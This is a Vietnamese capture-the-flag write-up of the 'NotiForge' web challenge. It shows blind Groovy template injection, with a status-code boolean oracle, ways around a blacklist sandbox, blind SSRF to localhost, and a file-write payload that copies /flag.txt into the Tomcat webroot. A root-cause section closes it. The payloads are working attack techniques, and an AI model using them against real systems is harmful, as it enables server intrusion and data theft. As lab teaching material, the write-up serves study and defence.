# NotiForge

| Competition | VCS CTF 2026 |
| ----------- | ------------ |
| Category    | Web Exploitation |

## Prerequisite

- **Server-Side Template Injection (Groovy GString)**
- **Boolean oracle qua HTTP status**
- **Java File I/O**

## Solution

NotiForge là một notification template studio. Form cho phép nhập `name` và `template` với placeholder `${name}`, `${product}` rồi gửi test notification. Server render template ở phía sau nhưng response không trả nội dung đã render, chỉ báo đã queue hoặc lỗi render. Các request trong bài gửi kèm token challenge qua header `X-VCS-Token`.

![Giao diện NotiForge](./assets/01.png)

### Khảo sát trang chủ và API

Trang chủ là HTML tĩnh của NotiForge. Form có input `name` (mặc định `Dana`) và textarea `template`; phần giới thiệu ghi nội dung notification được render server-side từ template DSL:

```html
    <title>NotiForge — Notification Studio</title>
    <!-- NotiForge 1.0 · notification previews are rendered server-side from your template DSL -->
                <p class="muted">
                    Draft the message your customers receive and queue a test send.
                    Use <code>${name}</code> and <code>${product}</code> placeholders
                    to personalize it. The rendered notification is delivered to the
                    recipient — it is not shown here.
                </p>
                <textarea id="template" rows="6">Hi ${name}, welcome to ${product}!</textarea>
    <script src="static/app.js"></script>
```

`static/app.js` (1420 byte) chỉ đọc hai field từ DOM, encode rồi gửi form tới `api/preview`:

```javascript
    var template = document.getElementById("template").value;
    var name = document.getElementById("name").value;

    status.textContent = "queuing…";
    status.className = "status";

    var body = "template=" + encodeURIComponent(template) +
               "&name=" + encodeURIComponent(name);

    fetch("api/preview", {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: body
```

Endpoint `/api/preview` chỉ nhận form fields `template` và `name`. Response thành công là `{"status":"queued"}` (HTTP 200), lỗi render là `{"error":"template could not be rendered"}` (HTTP 400).

| Request | HTTP | Response hoặc header ghi nhận |
| --- | --- | --- |
| `GET /api/preview` | 200 | `{"usage":"POST template=<string>&name=<string>"}` |
| `POST /api/preview (template + name=Dana)` | 200 | `{"status":"queued"}` |
| `POST /api/preview (thiếu template)` | 400 | `{"error":"missing 'template' parameter"}` |
| `POST /api/preview (thiếu name)` | 200 | `{"status":"queued"}` |
| `OPTIONS /api/preview` | 200 | `Allow: GET, HEAD, POST, OPTIONS` |
| `PUT /api/preview` | 405 | - |
| `DELETE /api/preview` | 405 | - |
| `GET /index.html` | 200 | - |
| `GET /static/style.css` | 200 | - |
| `GET /static` | 302 | `Location: /static/` |
| `GET /index.jsp` | 403 | - |
| `GET /api` | 404 | - |

Các path GET khác đã thử đều trả 404 (39 path), ví dụ: `/.env`, `/.git/HEAD`, `/WEB-INF/web.xml`, `/actuator`, `/actuator/env`, `/actuator/health`, `/actuator/mappings`, `/admin`, `/api`, `/api/`. Trang lỗi 403/405/404 có định dạng status report kiểu Tomcat; header `Server` trong các response là `nginx`. Form chỉ có hai field `template` và `name`, không có field URL hay callback.

### Xác nhận template injection và nhận diện engine

Vì response không trả rendered output, em dùng status HTTP làm tín hiệu. `${1+1}` trả 200 `queued`, còn `${foo}` trả 400 `template could not be rendered`; điều này xác nhận server evaluate biểu thức trong `${...}`. Để phân biệt engine JavaScript với Groovy/JVM, em gửi thêm hai nhóm biểu thức và so sánh status trả về.

![Xác nhận template injection và lỗi render 400](./assets/02.png)

| Nhóm | Biểu thức | HTTP | Response |
| --- | --- | --- | --- |
| Cơ bản | `${1+1}` | 200 | `{"status":"queued"}` |
| Cơ bản | `${foo}` | 400 | `{"error":"template could not be rendered"}` |
| Cơ bản | `${name` | 400 | `{"error":"template could not be rendered"}` |
| JS-style | `${globalThis}` | 400 | `{"error":"template could not be rendered"}` |
| JS-style | `${typeof name}` | 400 | `{"error":"template could not be rendered"}` |
| JS-style | `${(()=>1)()}` | 400 | `{"error":"template could not be rendered"}` |
| JS-style | `${name.length}` | 400 | `{"error":"template could not be rendered"}` |
| JS-style | `${undefined}` | 400 | `{"error":"template could not be rendered"}` |
| Groovy/JVM | `${'abc'.length()}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${name.size()}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${[1,2,3].size()}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${(1..3)}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${[a:1]}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${null ?: 'x'}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${'x'.padLeft(3)}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${'a' * 3}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${Integer.MAX_VALUE}` | 200 | `{"status":"queued"}` |
| Groovy/JVM | `${new java.util.HashMap()}` | 200 | `{"status":"queued"}` |

![Đối chiếu engine JavaScript-style và Groovy/JVM](./assets/03.png)

Ở nhóm JS-style, `typeof`, `globalThis`, arrow function, `name.length` dạng property, `undefined` và `constructor` đều trả lỗi. Ở nhóm Groovy/JVM, `.size()`, `length()` dạng method, range `(1..3)`, map literal `[a:1]`, elvis `?:`, `padLeft`, nhân String, `Integer.MAX_VALUE` và `new java.util.HashMap()` đều qua. Riêng `name.length` lỗi còn `name.length()` và `name.size()` chạy, khớp với String trên Groovy/JVM hơn là JavaScript. Engine khớp với Groovy GString evaluation; kết luận này dựa trên hành vi black-box, chưa đọc source server.

### Boolean oracle 200/400

Ternary của Groovy chỉ evaluate nhánh được chọn. Đặt một identifier không tồn tại ở nhánh sai để biến điều kiện boolean thành status HTTP:

| Biểu thức | HTTP | Response |
| --- | --- | --- |
| `${true ? 1 : foo}` | 200 | `{"status":"queued"}` |
| `${false ? 1 : foo}` | 400 | `{"error":"template could not be rendered"}` |
| `${false ? foo : 1}` | 200 | `{"status":"queued"}` |
| `${true ? 1 : vcs_oracle_undefined_ident}` | 200 | `{"status":"queued"}` |
| `${false ? 1 : vcs_oracle_undefined_ident}` | 400 | `{"error":"template could not be rendered"}` |
| `${new File('/etc/hostname').exists() ? 1 : vcs_oracle_undefined_ident}` | 200 | `{"status":"queued"}` |
| `${new File('/no-such-vcs-file-xyz').exists() ? 1 : vcs_oracle_undefined_ident}` | 400 | `{"error":"template could not be rendered"}` |

Template `${(điều_kiện) ? 1 : vcs_oracle_undefined_ident}` vì vậy trả 200 khi điều kiện đúng và 400 khi điều kiện sai. Đây là kênh đọc kết quả cho toàn bộ phần sau.

### Sandbox cho phép và chặn gì

Nhóm biểu thức dưới đây kiểm tra các API hay bị blacklist và các class liên quan file/network:

| Nhóm | Biểu thức | HTTP | Response |
| --- | --- | --- | --- |
| Bị chặn | `${System}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${System.getenv()}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${Runtime}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${Runtime.getRuntime()}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${name.getClass()}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${this.metaClass}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${'abc'.metaClass}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${this.classLoader}` | 400 | `{"error":"template could not be rendered"}` |
| Bị chặn | `${name.class}` | 400 | `{"error":"template could not be rendered"}` |
| Dùng được | `${new File('/etc/hostname')}` | 200 | `{"status":"queued"}` |
| Dùng được | `${new File('/etc/hostname').exists()}` | 200 | `{"status":"queued"}` |
| Dùng được | `${new File('/etc/hostname').text}` | 200 | `{"status":"queued"}` |
| Dùng được | `${new java.util.HashMap()}` | 200 | `{"status":"queued"}` |
| Dùng được | `${Thread.sleep(100)}` | 200 | `{"status":"queued"}` |
| Dùng được | `${sleep(100)}` | 200 | `{"status":"queued"}` |
| Dùng được | `${new java.net.URL('http://127.0.0.1:8080/')}` | 200 | `{"status":"queued"}` |
| Dùng được | `${this.binding}` | 200 | `{"status":"queued"}` |

![Sandbox chặn System/Runtime/reflection nhưng cho phép File và URL](./assets/04.png)

Hành vi quan sát được giống blacklist theo tên API: `System`, `Runtime`, `getClass`, `metaClass`, `classLoader`, `.class` bị chặn; `java.io.File`, `java.net.URL`, `HashMap` và `Thread.sleep`/`sleep` vẫn dùng được. Đây là điểm yếu chính của sandbox: chỉ cần đổi sang class hoặc method khác là vượt qua.

### Prototype pollution: không có dấu hiệu

Backend chạy trên Tomcat/JVM và Groovy nên không có prototype chain kiểu JavaScript ở phía server. Frontend `static/app.js` chỉ đọc value từ DOM, dùng `encodeURIComponent` rồi gửi form; không có đoạn parse query string hay merge object. Hai thử nghiệm bổ sung:

```text
POST JSON body {"template":"${7*7}","name":"Dana"} -> 400 {"error":"missing 'template' parameter"}
POST form thêm name=__proto__[polluted] và constructor[prototype][x]=1 -> 200 {"status":"queued"}
```

JSON body không được endpoint đọc (báo thiếu `template`); form có thêm field lạ vẫn queued và không quan sát thấy hiệu ứng nào. Trong phạm vi các thử nghiệm đã chạy, không có dấu hiệu prototype pollution.

### SSRF (blind) qua java.net.URL

`new java.net.URL(...)` nằm trong nhóm dùng được. Gọi `.text` sẽ thực hiện HTTP GET từ server; kết quả không hiển thị nhưng kiểm được bằng boolean oracle. Hai điều kiện gọi Tomcat nội bộ ở `127.0.0.1:8080`:

| Điều kiện | HTTP | Kết quả |
| --- | --- | --- |
| `new java.net.URL('http://127.0.0.1:8080/api/preview').text.contains('usage')` | 200 | TRUE |
| `new java.net.URL('http://127.0.0.1:8080/').text.length() > 0` | 200 | TRUE |

Cả hai điều kiện đều trả TRUE, tức server thực hiện request nội bộ tới `127.0.0.1:8080` và đọc được response. SSRF blind tồn tại qua cùng lỗ hổng template; em không dùng hướng này để lấy flag vì thao tác file ngắn hơn.

### Đọc file và xác định webroot

Với `new File(...)`, sandbox cho phép `exists()`, `canRead()`, `canWrite()` và đọc `.text`. Mỗi điều kiện dưới đây chạy qua ternary oracle; status 200 nghĩa đúng, 400 nghĩa sai:

| Điều kiện | HTTP | Kết quả |
| --- | --- | --- |
| `new File('/etc/hostname').exists()` | 200 | TRUE |
| `new File('/no-such-vcs-file-xyz').exists()` | 400 | false |
| `new File('/usr/local/tomcat/webapps/ROOT/index.html').exists()` | 200 | TRUE |
| `new File('/usr/local/tomcat/webapps/ROOT/static/style.css').exists()` | 200 | TRUE |
| `new File('/usr/local/tomcat/webapps/ROOT/WEB-INF/web.xml').exists()` | 200 | TRUE |
| `new File('/proc/self/cwd/webapps/ROOT/index.html').exists()` | 200 | TRUE |
| `new File('/flag.txt').exists()` | 200 | TRUE |
| `new File('/flag.txt').canRead()` | 200 | TRUE |
| `new File('/flag.txt').text.length() > 20` | 200 | TRUE |
| `new File('/flag.txt').text.length() > 50` | 400 | false |
| `new File('/usr/local/tomcat/webapps/ROOT').canWrite()` | 200 | TRUE |
| `new File('/usr/local/tomcat/webapps/ROOT/static').canWrite()` | 400 | false |

Các vị trí flag phổ biến khác cũng được thử bằng `.exists()`: 17 điều kiện trả false, ví dụ `/FLAG`, `/app/flag`, `/app/flag.txt`, `/challenge/flag`. `/flag.txt` trả 200 cho `exists()` và `canRead()`; điều kiện độ dài `.text > 20` trả 200 còn `.text > 50` trả 400 (độ dài nằm trong khoảng 21 đến 50). Webroot xác định là `/usr/local/tomcat/webapps/ROOT`: các file `index.html`, `static/style.css`, `WEB-INF/web.xml` đều tồn tại, và `/proc/self/cwd/webapps/ROOT/index.html` cũng tồn tại. Thư mục `/usr/local/tomcat/webapps/ROOT` ghi được (`canWrite()` trả 200), còn thư mục `static` không ghi được (400).

### Ghi flag ra webroot

Vì webroot ghi được, em đổi kênh exfil: payload đọc nội dung `/flag.txt` rồi ghi vào `/usr/local/tomcat/webapps/ROOT/vcs13341_flag_dump.txt` bằng `File.write(...)`. Hai dòng form field của request:

```text
template=${new File('/usr/local/tomcat/webapps/ROOT/vcs13341_flag_dump.txt').write(new File('/flag.txt').text)}
name=Dana
```

Response của request ghi file là `200 {"status":"queued"}`. File nằm trong webroot nên có thể lấy qua HTTP GET bình thường.

![Form đã điền payload ghi flag ra webroot](./assets/05.png)

![Server báo notification đã được queue thành công](./assets/06.png)

### Lấy flag qua HTTP

Gửi GET tới file vừa ghi. Kết quả status, content type và content length khớp với 32 byte body nhận được:

![Transcript request ghi file và lấy flag](./assets/07.png)

```http
GET http://challenges.vcslab.net:13341/vcs13341_flag_dump.txt
-> 200
Content-Type: text/plain
Content-Length: 32
```

Body trả về chính là flag:

```text
VCS{N0t1fic4Tion_f0r93_aha1kxl}
```

Hexdump của 32 byte body (kèm newline cuối):

```text
00000000  56 43 53 7b 4e 30 74 31 66 69 63 34 54 69 6f 6e  VCS{N0t1fic4Tion
00000010  5f 66 30 72 39 33 5f 61 68 61 31 6b 78 6c 7d 0a  _f0r93_aha1kxl}.
```

`len(body) = 32`; `repr` của bytes là `b'VCS{N0t1fic4Tion_f0r93_aha1kxl}\n'`.

![Flag trả về từ file trong webroot](./assets/08.png)

### Root cause

Endpoint `/api/preview` nhận field `template` từ người dùng rồi evaluate các biểu thức `${...}` như Groovy GString. DSL mà trang mô tả chỉ cần thay hai placeholder `${name}` và `${product}`, nhưng implementation dùng expression evaluation cho toàn bộ template. Sandbox dạng blacklist chặn `System`, `Runtime`, `getClass`, `metaClass`, `classLoader` mà vẫn để `java.io.File` và `java.net.URL` hoạt động, nên chỉ cần đổi class hoặc method khác là vượt qua.

### Flag:

```text
VCS{N0t1fic4Tion_f0r93_aha1kxl}
```
